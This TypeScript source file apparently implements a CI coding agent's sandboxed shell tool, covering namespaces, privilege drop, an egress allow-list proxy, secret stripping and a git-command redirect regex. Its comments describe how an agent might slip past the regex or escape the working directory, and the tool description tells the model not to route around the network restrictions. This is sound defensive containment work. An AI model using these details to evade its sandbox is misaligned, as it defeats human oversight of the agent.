        `${setup} ${netup}${pathRestore}${homeInit}${params.command}`,
      ],
      env: { ...envWithoutPath, PATH: TRUSTED_PATH, SANDBOX_PATH: sandboxPath },
    };
  }

  const envArgs: string[] = [];
  for (const [k, v] of Object.entries(envWithoutPath)) {
    if (v !== undefined) {
      envArgs.push(`${k}=${v}`);
    }
  }
  // drop back to original user after PROC_CLEANUP / FS_MOUNTS so files aren't
  // owned by root. sudo is only needed for unshare + the mount setup; the
  // actual command should run as the normal user to avoid ownership
  // mismatches with files created by the Node.js parent process.
  const { uid, gid } = userInfo();
  const dropArgs = dropPrivilegesArgs(uid, gid);
  // setpriv leaves the environment alone (unlike `su`, which can reset PATH via
  // ALWAYS_SET_PATH in /etc/login.defs), so the restore below, after the drop, is what
  // gives the command its PATH back.
  // enforce the timeout INSIDE the namespace with coreutils `timeout`. The
  // process group here descends from root-owned `sudo`, so the unprivileged
  // Node parent's killProcessGroup() gets EPERM and can't stop a runaway child
  // — it survives to (and past) the JS ceiling. `timeout` runs as the same
  // unprivileged user as the command, kills reliably, and --kill-after=5
  // escalates to SIGKILL 5s after the initial SIGTERM if the child ignores it.
  // Background procs pass no timeoutMs (they run until kill_background).
  const userCommand =
    params.timeoutMs && params.timeoutMs > 0
      ? `timeout --kill-after=5 --signal=TERM ${Math.ceil(params.timeoutMs / 1000)}s bash -c ${shSingleQuote(params.command)}`
      : params.command;
  envArgs.push(`SANDBOX_PATH=${sandboxPath}`);
  // the relay runs as the user, not root: root must never exec a binary the
  // sandboxed user could have replaced.
  const netup = net
    ? `${netnsStartupScript({ socketPath: relaySocket, nodePath: process.execPath, dropArgs })} `
    : offline
      ? `${LOOPBACK_UP} `
      : "";
  return {
    cmd: root.sudo,
    args: [
      root.env,
      `PATH=${TRUSTED_PATH}`,
      ...envArgs,
      root.unshare,
      "--pid",
      "--fork",
      "--mount-proc",
      ...netFlag,
      root.bash,
      "-c",
      `${setup} ${netup}exec ${shSingleQuote(root.setpriv)} ${dropArgs.join(" ")} ${shSingleQuote(root.bash)} -c ${shSingleQuote(pathRestore + homeInit + userCommand)}`,
    ],
    // nothing rides sudo's own environment: it is handed over as `env` arguments
    env: {},
  };
}

/** is the shell sandboxed (CI) with its network restricted to the allow-list? */
function shellNetworkRestricted(method: SandboxMethod): method is SandboxedMethod {
  return method !== "none" && shellNetworkPolicy().mode === "allowlist";
}

/** cached: can this runner give the shell its own network namespace and relay? */
let netnsAvailable: boolean | undefined;

/**
 * Probe the real invocation (namespace, loopback, relay start-up, privilege
 * drop) around `true`. One probe per process; any failure, a missing `ip` or
 * `setpriv` included, means "no", and the shell then refuses to run.
 */
function canIsolateNetwork(method: SandboxedMethod): boolean {
  if (netnsAvailable !== undefined) return netnsAvailable;
  // a stand-in for a proxy's socket: the launcher binds it like the real one, so the probe
  // also proves that the runner can make the mounts that keep each command to its own proxy
  const stand = join(egressSocketDir(), "probe.sock");
  writeFileSync(stand, "");
  recordEgressSocket(stand);
  const probe = sandboxInvocation(method, {
    command: "true",
    env: { PATH: runnerEnv.PATH },
    socketPath: stand,
  });
  try {
    const result = spawnSync(probe.cmd, probe.args, {
      timeout: 15_000,
      stdio: "ignore",
      env: probe.env,
    });
    netnsAvailable = result.status === 0;
  } catch {
    netnsAvailable = false;
  }
  rmSync(stand, { force: true });
  log.debug(`shell network namespace ${netnsAvailable ? "available" : "unavailable"}`);
  return netnsAvailable;
}

/**
 * Get the shell's network ready before a spawn: start the egress proxy, or
 * refuse. Outside CI there is no sandbox (see `detectSandboxMethod`), so nothing
 * here applies. In CI a runner that cannot give the shell its own network
 * namespace fails CLOSED, as the missing PID namespace does, unless the repo set
 * `shell_network: open`.
 */
function prepareShellNetwork(
  offline = false,
  egressHosts?: readonly string[],
): Promise<unknown> | undefined {
  const method = detectSandboxMethod();
  if (method === "none") return undefined;
  if (offline) {
    // no proxy to start: the command gets a namespace with no route at all
    if (!canIsolateNetwork(method)) {
      const message =
        "the sandboxed command was not started: this runner cannot give it its own network namespace " +
        "(it needs `unshare --net`, `ip` and `setpriv`), so it cannot be run without a network.";
      noteShellNetworkUnavailable(message);
      throw new Error(message);
    }
    return undefined;
  }
  if (!shellNetworkRestricted(method)) {
    announceOpenShellNetwork();
    return undefined;
  }
  if (!canIsolateNetwork(method)) {
    const message =
      "the sandboxed shell was not started: this runner cannot give it its own network namespace " +
      "(it needs `unshare --net`, `ip` and `setpriv`), so its network access cannot be limited to an allow-list. " +
      "Set `shell_network: open` in the repo config to run it with unrestricted network access instead.";
    noteShellNetworkUnavailable(message);
    throw new Error(message);
  }
  // only the first call has anything to wait for; later ones stay synchronous, so a
  // spawn is not pushed a tick later than it always was.
  if (egressHosts !== undefined) {
    return egressSocketPath(egressHosts) === undefined
      ? ensureScopedEgressProxy(egressHosts)
      : undefined;
  }
  return egressSocketPath() === undefined ? ensureEgressProxy() : undefined;
}

function spawnShell(params: SpawnParams): ChildProcess {
  const spawnOpts = {
    env: params.env,
    cwd: params.cwd,
    stdio: params.stdio,
    detached: true,
  };
  const sandboxMethod = detectSandboxMethod();
  const ci = isCiRun();

  if (ci && sandboxMethod === "none") {
    throw new Error(
      "pid namespace isolation is required in CI but unavailable (both unshare and sudo unshare failed)",
    );
  }

  if (sandboxMethod === "none") {
    return spawn("bash", ["-c", params.command], spawnOpts);
  }

  // resolve the actual git repo root (NOT params.cwd which is
  // agent-controllable via `working_directory`, NOT process.cwd() which may
  // have been chdir'd to payload.cwd in main.ts). resolveRepoRoot prefers
  // $GITHUB_WORKSPACE in CI and falls back to `git rev-parse`.
  const repoRoot = resolveRepoRoot();

  let socketPath: string | undefined;
  if (!params.offline && shellNetworkRestricted(sandboxMethod)) {
    socketPath = egressSocketPath(params.egressHosts);
    if (!socketPath) {
      throw new Error(
        "the shell's network proxy is not running; refusing to start it unrestricted",
      );
    }
  }

  const invocation = sandboxInvocation(sandboxMethod, {
    command: params.command,
    env: params.env,
    repoDir: repoRoot,
    cwd: params.cwd,
    timeoutMs: params.timeoutMs,
    socketPath,
    offline: params.offline,
    privateHome: params.privateHome,
  });
  return spawn(invocation.cmd, invocation.args, { ...spawnOpts, env: invocation.env });
}

/** signal a process group through `sudo`. Background procs spawned under
 * sudo-unshare belong to a root-owned group, so the unprivileged Node parent's
 * process.kill(-pid) gets EPERM; `sudo kill` (already proven available by the
 * sudo-unshare probe) reaches it. A negative pid targets the whole group,
 * matching process.kill(-pid) semantics. Best-effort — swallows failures. */
function sudoKillGroup(pid: number, signal: "SIGTERM" | "SIGKILL"): void {
  const flag = signal === "SIGKILL" ? "-KILL" : "-TERM";
  // sudo by its absolute path, and `kill` looked up only in root-owned directories: this
  // spawn runs in the action process, so a `sudo` or `kill` planted on PATH would run
  // there with the run's secrets
  const sudo = trustedBinary("sudo");
  if (!sudo) return;
  try {
    spawnSync(sudo, ["kill", flag, `-${pid}`], {
      timeout: 5000,
      stdio: "ignore",
      env: { PATH: TRUSTED_PATH },
    });
  } catch {
    /* nothing more we can do from here */
  }
}

/**
 * Signal a background process's whole group, whichever way it was sandboxed.
 * Under `sudo unshare` the group is owned by root, so `process.kill(-pid)` gets
 * EPERM and the kill has to go through sudo; elsewhere the plain kill works.
 * "No such process" is the group already being gone and is silent; any other
 * failure is logged, because a process that outlives the step keeps write access
 * to the workspace and $HOME during the workflow's later steps.
 */
export function signalBackgroundGroup(pid: number, signal: "SIGTERM" | "SIGKILL"): void {
  if (getSandboxMethod() === "sudo-unshare") {
    sudoKillGroup(pid, signal);
    return;
  }
  try {
    process.kill(-pid, signal);
  } catch (error) {
    if ((error as NodeJS.ErrnoException).code !== "ESRCH") {
      log.warning(`could not ${signal} background process group ${pid}: ${errorMessage(error)}`);
    }
  }
}

/** SIGTERM a process group, give it 200ms to exit cleanly, then SIGKILL it.
 * `signal` delivers one signal to the group; a throw from it propagates. */
async function termThenKill(signal: (sig: "SIGTERM" | "SIGKILL") => void): Promise<void> {
  signal("SIGTERM");
  await sleep(200);
  signal("SIGKILL");
}

/** kill process and its entire process group */
async function killProcessGroup(proc: ChildProcess): Promise<void> {
  const pid = proc.pid;
  if (!pid) return;
  try {
    await termThenKill((sig) => process.kill(-pid, sig));
  } catch {
    try {
      proc.kill("SIGKILL");
    } catch {
      /* already dead */
    }
  }
}

/** chars of shell output kept inline in the agent reply. anything past this
 * blows the agent's context budget on commands that dump big logs (test
 * runners, build tools, grep on large trees), so the overflow is spilled
 * to a tempfile the agent can re-read selectively (cat/tail/grep). */
export const MAX_OUTPUT_CHARS = 5000;

/** if `output` exceeds `MAX_OUTPUT_CHARS`, persist the captured output (itself
 * bounded by `MAX_CAPTURE_CHARS`) to a tempfile and return the last
 * `MAX_OUTPUT_CHARS` prefixed with a sentinel pointing at the saved path.
 * otherwise return as-is. */
export function capOutput(output: string): string {
  if (output.length <= MAX_OUTPUT_CHARS) return output;
  const fullPath = writeToolOutputFile(
    getTempDir(),
    `shell-${randomUUID().slice(0, 8)}.log`,
    output,
  );
  const elided = output.length - MAX_OUTPUT_CHARS;
  return `... [${elided} chars truncated; output saved to ${fullPath}] ...\n${output.slice(-MAX_OUTPUT_CHARS)}`;
}

/** hard ceiling on the stdout/stderr we hold in memory WHILE a command runs.
 * `capOutput` only spills to a tempfile AFTER exit, so without this the live
 * accumulator grows by string-concat on every `data` event — a child that streams
 * hundreds of MB before exiting (runaway build/test, `cat` of a huge file) can OOM the
 * runner first. Tail-preferring: the newest output, where errors surface, wins —
 * which also matches `capOutput` keeping the tail. Set far above MAX_OUTPUT_CHARS so it
 * never interferes with normal output, only bounds the pathological case. */
export const MAX_CAPTURE_CHARS = 5_000_000;

/** A string accumulator bounded to ~`limit` chars, keeping the TAIL. The trim is
 * amortized (the buffer is allowed to reach 2× before slicing back) so steady-state
 * appends stay O(1). `droppedChars()` reports how much of the head was discarded. */
export function createCappedBuffer(limit: number) {
  let buf = "";
  let dropped = 0;
  const slack = limit * 2;
  const trim = (): void => {
    if (buf.length > limit) {
      const cut = buf.length - limit;
      buf = buf.slice(cut);
      dropped += cut;
    }
  };
  return {
    push(chunk: string): void {
      buf += chunk;
      if (buf.length > slack) trim();
    },
    value(): string {
      trim();
      return buf;
    },
    droppedChars(): number {
      trim();
      return dropped;
    },
  };
}

// detect `git` as a command invocation in any position a shell would start a new
// command: at the start, after a separator (`;`, `&`, `|`, newline, carriage
// return), or inside a subshell / command substitution / brace group (`(`,
// backtick, `$(`, `{`). Tolerates one or more launcher prefixes
// (`sudo`/`env`/`command`/`exec`/`nohup`). Matches `git` only when followed by
// whitespace or end-of-string, so it never fires on `.gitignore`, `digit`,
// `legit`, `git-lfs`, etc.
//
// NOTE: this is a UX redirect to the dedicated git tools, NOT a security
// boundary — in restricted mode the shell runs in a stripped, token-free sandbox
// with `.git` mounted read-only, so a `git` the agent slips past this still has
// no credentials and can't tamper with repo config. The detection is kept broad
// so the redirect isn't trivially defeated, but it is NOT relied on to contain a
// hostile `git` — that is the sandbox's job.
const GIT_INVOCATION =
  /(?:^|\$\(|[\n\r;&|`({])\s*(?:(?:sudo|env|command|exec|nohup)\s+)*git(?:\s|$)/;

function isGitCommand(command: string): boolean {
  return GIT_INVOCATION.test(command.trim());
}

/**
 * The directory a shell command starts in: `requested` when the agent named one, else the
 * engine's own working directory. The agent chooses `working_directory`, so it must name a
 * place the shell is meant to work in: the checkout, or the run's temp dir. Anything else
 * (the runner's home, `/etc`, the action's own tree) is refused. Symlinks are resolved
 * first, so a link inside the checkout that points out of it is refused too, and the
 * command starts in the real path.
 */
export function resolveShellWorkingDirectory(requested: string | undefined): string {
  if (requested === undefined) return process.cwd();
  let real: string;
  try {
    real = realpathSync(resolve(requested));
  } catch {
    throw new Error(`working_directory ${requested} does not exist`);
  }
  const allowed = [resolveRepoRoot(), readTempDir()].flatMap((root) => {
    if (!root) return [];
    try {
      return [realpathSync(root)];
    } catch {
      return [];
    }
  });
  if (!allowed.some((root) => within(real, root))) {
    throw new Error(
      `working_directory ${requested} is outside the repository and the run's temp directory; ` +
        "the shell only works inside them",
    );
  }
  return real;
}

export function ShellTool(ctx: ToolContext) {
  return tool({
    name: "shell",
    timeoutMs: 120_000,
    description: `Execute shell commands securely. Environment is filtered to remove API keys and secrets. NOT for git: any command running \`git\` is refused here — use the git tool (and push_branch / git_fetch).

Example: \`shell({ command: "pnpm test", description: "run the test suite" })\`.

Use this tool to:
- Run shell commands (ls, cat, grep, find, etc.)
- Execute build tools (npm, pnpm, cargo, make, etc.)
- Run tests and linters

Network access is limited to an allow-list (the Terraform and OpenTofu registries, PyPI's file host, GitHub's download hosts such as codeload.github.com; not the npm or yarn registries) reached through a proxy; any other host is refused and logged, and the repo owner adds hosts to the repo config. github.com is not reachable from here, and neither is pypi.org, unless the workflow opted in: fetch a GitHub archive from codeload.github.com, and use the git and push tools for git. Do not try to route around it.

Output is capped at ${MAX_OUTPUT_CHARS} chars: if exceeded, only the tail is returned and the captured output is saved to a tempfile (path included in the response). Re-read the tempfile with cat/tail/grep when you need more.

Do NOT use this tool for git commands — use the dedicated git tools instead.`,
    parameters: ShellParams,
    execute: execute(async (params) => {
      if (isGitCommand(params.command)) {
        throw new Error(
          "git commands are not allowed in the shell tool. use the dedicated git tools instead:\n" +
            "- git: local operations (status, log, diff, add, commit, checkout, merge, rebase, etc.)\n" +
            "- push_branch: push to remote (handles authentication)\n" +
            "- git_fetch: fetch from remote (handles authentication)\n" +
            "- checkout_pr: check out PR branches",
        );
      }

      const timeout = resolveShellTimeout(params.timeout);
      const cwd = resolveShellWorkingDirectory(params.working_directory);
      // "enabled" widens the command surface, not credential access: inherit
      // still denies secret-bearing names, so no shell mode exposes a secret, and
      // `shellEnv` also strips every GitHub and registry token by name.
      const env = shellEnv(ctx.payload.shell === "enabled" ? "inherit" : "restricted");
      const networkReady = prepareShellNetwork();
      if (networkReady) await networkReady;

      if (params.background) {
        const tempDir = getTempDir();
        const handle = `bg-${randomUUID().slice(0, 8)}`;
        const outputPath = join(tempDir, `${handle}.log`);
        const pidPath = join(tempDir, `${handle}.pid`);
        const logFd = openSync(outputPath, "ax", 0o644);
        let proc: ChildProcess;
        try {
          proc = spawnShell({
            command: params.command,
            env,
            cwd,
            stdio: ["ignore", logFd, logFd],
          });
        } finally {
          closeSync(logFd);
        }
        if (!proc.pid) {
          throw new Error("failed to start background process");
        }
        proc.unref();
        writeFileSync(pidPath, `${proc.pid}\n`, { flag: "wx" });
        ctx.toolState.backgroundProcesses.set(handle, {
          pid: proc.pid,
          outputPath,
          pidPath,
        });
        return {
          handle,
          outputPath,
          pidPath,
          message: `started background process ${handle} (pid ${proc.pid})`,
        };
      }

      const result = await runSandboxed({ command: params.command, env, cwd, timeout });
      const trimmed = result.output.trim();
      if (result.exitCode !== 0) {
        log.info(`shell command failed with exit code ${result.exitCode}: ${params.command}`);
        if (trimmed) log.info(`output: ${trimmed}`);
      }

      return {
        output: capOutput(trimmed),
        exit_code: result.exitCode,
        timed_out: result.timedOut,
      };
    }),
  });
}

/**
 * run one foreground command in the shell tool's sandbox and collect its
 * bounded output. shared by the `shell` tool and the lifecycle hooks, so both
 * get the same namespace, mounts and timeout enforcement. `exitCode` is 124 on
 * a timeout, 128+signo when a signal ended it (the shell's own convention), and
 * -1 only when the process never started — `spawnError` then says why. throws
 * when CI offers no PID-namespace isolation (see `spawnShell`), or no network
 * namespace to hold the shell to the allow-list (see `prepareShellNetwork`).
 */
export async function runSandboxed(params: {
  command: string;
  env: Record<string, string | undefined>;
  cwd: string;
  timeout: number;
  /** live-stream chunks as they arrive, on top of the buffered `output`.
   * lifecycle hooks use this to keep a long `pnpm test` visible in the
   * workflow log instead of silent until it exits. */
  onStdout?: (chunk: string) => void;
  onStderr?: (chunk: string) => void;
  /**
   * `"shell"` (the default): the network is the shell's, the allow-list the repo configured.
   * `"none"`: the command gets a network namespace with no route out at all, for work that
   * needs no network. Refused, like the shell, when the runner cannot give it a namespace.
   */
  network?: "shell" | "none";
  /**
   * With `network: "shell"`: the hostnames this command may reach instead of the shell's
   * allow-list (a narrower list, for code that holds credentials). Ignored when the repo set
   * `shell_network: open`, which is its own explicit opt-out.
   */
  egressHosts?: readonly string[];
  /** bytes written to the command's stdin, which is then closed; without it stdin is empty. */
  input?: Uint8Array;
  /** the most of each stream kept in memory (the tail); default {@link MAX_CAPTURE_CHARS}. */
  captureLimit?: number;
  /**
   * A directory the caller made for this command alone, to be its home: a tmpfs over it in the
   * command's own namespace, with `HOME`, the XDG directories and `TMPDIR` under it, instead of
   * the shell's home. For a command that holds a credential and must not read what the agent
   * could write into the shell's home (`~/.gitconfig`, `~/.config/<tool>`).
   */
  privateHome?: string;
}): Promise<SandboxedRun> {
  const offline = params.network === "none";
  const networkReady = prepareShellNetwork(offline, params.egressHosts);
  if (networkReady) await networkReady;
  const proc = spawnShell({
    command: params.command,
    env: params.env,
    cwd: params.cwd,
    stdio: [params.input === undefined ? "ignore" : "pipe", "pipe", "pipe"],
    timeoutMs: params.timeout,
    offline,
    ...(params.egressHosts === undefined ? {} : { egressHosts: params.egressHosts }),
    ...(params.privateHome === undefined ? {} : { privateHome: params.privateHome }),
  });

  if (params.input !== undefined) {
    // a command that exits without reading its input closes the pipe: not a failure of ours
    proc.stdin?.on("error", () => {});
    proc.stdin?.end(params.input);
  }

  // bound the in-memory accumulators so a child that streams more than
  // MAX_CAPTURE_CHARS before exiting can't OOM the runner before capOutput runs.
  const limit = params.captureLimit ?? MAX_CAPTURE_CHARS;
  const stdoutBuf = createCappedBuffer(limit);
  const stderrBuf = createCappedBuffer(limit);
  let timedOut = false,
    exited = false;
  proc.stdout?.on("data", (chunk: Buffer) => {
    const text = chunk.toString();
    stdoutBuf.push(text);
    params.onStdout?.(text);
  });
  proc.stderr?.on("data", (chunk: Buffer) => {
    const text = chunk.toString();
    stderrBuf.push(text);
    params.onStderr?.(text);
  });

  const timeoutId = setTimeout(() => {
    if (exited) return;
    timedOut = true;
    // setTimeout can't await the callback, so observe the kill promise here —
    // a kill failure is logged instead of becoming a silent unhandled rejection.
    // The exit race still resolves the call either way.
    void killProcessGroup(proc).catch((err) => {
      log.warning(`shell timeout: failed to kill process group: ${errorMessage(err)}`);
    });
  }, params.timeout);

  type Ended = { code: number | null; signal: NodeJS.Signals | null; spawnError?: string };
  const ended = await new Promise<Ended>((resolve) => {
    const done = (r: Ended) => {
      exited = true;
      clearTimeout(timeoutId);
      resolve(r);
    };
    proc.on("exit", (code, signal) => done({ code, signal }));
    // 'error' also fires when a KILL fails — EPERM against the root-owned group
    // under sudo-unshare — and the child is still running then. only an error
    // before a pid existed means it never started; anything later waits for
    // 'exit', which the in-namespace `timeout` still guarantees.
    proc.on("error", (err) => {
      if (proc.pid === undefined) done({ code: null, signal: null, spawnError: errorMessage(err) });
      else log.warning(`shell: ${errorMessage(err)}`);
    });
  });

  const stdout = stdoutBuf.value();
  const stderr = stderrBuf.value();
  let output = stderr ? (stdout ? `${stdout}\n${stderr}` : stderr) : stdout;
  // Note the head we discarded to bound memory. Appended at the END so it
  // survives capOutput's tail-keep and is visible inline.
  const droppedChars = stdoutBuf.droppedChars() + stderrBuf.droppedChars();
  if (droppedChars > 0)
    output = `${output}\n[${droppedChars} chars of earlier output dropped to bound runner memory]`;
  if (timedOut)
    output = output
      ? `${output}\n[timed out after ${params.timeout}ms]`
      : `[timed out after ${params.timeout}ms]`;

  let exitCode = ended.code ?? (timedOut ? 124 : -1);
  if (ended.code === null && !timedOut && ended.signal) {
    exitCode = 128 + (osConstants.signals[ended.signal] ?? 0);
    output = output ? `${output}\n[killed by ${ended.signal}]` : `[killed by ${ended.signal}]`;
  }
  return {
    output,
    stdout,
    stderr,
    droppedChars,
    exitCode,
    timedOut,
    ...(ended.spawnError === undefined ? {} : { spawnError: ended.spawnError }),
  };
}

/** what `runSandboxed` reports. `stdout` and `stderr` are the streams apart (tails if they were capped), set on every real run. */
export type SandboxedRun = {
  output: string;
  stdout?: string;
  stderr?: string;
  /** characters of the head of the two streams dropped to bound memory */
  droppedChars?: number;
  exitCode: number;
  timedOut: boolean;
  spawnError?: string;
};

/**
 * How a command that has to be sandboxed (it runs code the agent can write) is to be run:
 * `sandboxed` where this runner can give it the namespaces and seals of the shell,
 * `unavailable` where CI cannot (the shell refuses there too: never a fall back to the
 * host), and `unsandboxed` outside CI, where the shell itself runs plain `bash`.
 */
export function sandboxMode(): "sandboxed" | "unavailable" | "unsandboxed" {
  if (detectSandboxMethod() !== "none") return "sandboxed";
  return isCiRun() ? "unavailable" : "unsandboxed";
}

/**
 * `runSandboxed`, blocking, for the callers that are synchronous and need no network: the
 * command runs in the shell's PID and mount namespaces, with its seals and home, and in a
 * network namespace with no route out. Throws when the sandbox or the namespace is not
 * available (see {@link sandboxMode}); a command that failed comes back as a status.
 */
export function runSandboxedOfflineSync(params: {
  command: string;
  env: Record<string, string | undefined>;
  cwd: string;
  timeout: number;
  maxBuffer: number;
}): { status: number | null; stdout: string; stderr: string; error?: string } {
  const method = detectSandboxMethod();
  if (method === "none") {
    throw new Error("no sandbox on this runner: unshare and sudo unshare are both unavailable");
  }
  prepareShellNetwork(true);
  const invocation = sandboxInvocation(method, {
    command: params.command,
    env: params.env,
    repoDir: resolveRepoRoot(),
    cwd: params.cwd,
    timeoutMs: params.timeout,
    offline: true,
  });
  const result = spawnSync(invocation.cmd, invocation.args, {
    cwd: params.cwd,
    env: invocation.env,
    encoding: "utf-8",
    stdio: ["ignore", "pipe", "pipe"],
    timeout: params.timeout + 10_000,
    maxBuffer: params.maxBuffer,
  });
  return {
    status: result.status,
    stdout: result.stdout ?? "",
    stderr: result.stderr ?? "",
    ...(result.error ? { error: result.error.message } : {}),
  };
}

export const KillBackgroundParams = type({
  handle: type.string.describe("The handle of the background process to kill (e.g., bg-a1b2c3d4)"),
});

export function KillBackgroundTool(ctx: ToolContext) {
  return tool({
    mutates: true,
    reach: "local",
    name: "kill_background",
    description: `Kill a background process by its handle. Use this to stop dev servers or other long-running processes started with shell({ background: true }).`,
    parameters: KillBackgroundParams,
    execute: execute(async (params) => {
      const proc = ctx.toolState.backgroundProcesses.get(params.handle);
      if (!proc) {
        return {
          success: false,
          message: `no background process with handle ${params.handle}`,
        };
      }

      // under sudo-unshare the group is root-owned — process.kill(-pid) EPERMs,
      // so escalate straight through sudo. otherwise the unprivileged kill works.
      await termThenKill((sig) => signalBackgroundGroup(proc.pid, sig));

      ctx.toolState.backgroundProcesses.delete(params.handle);
      return {
        success: true,
        message: `killed background process ${params.handle} (pid ${proc.pid})`,
      };
    }),
  });
}
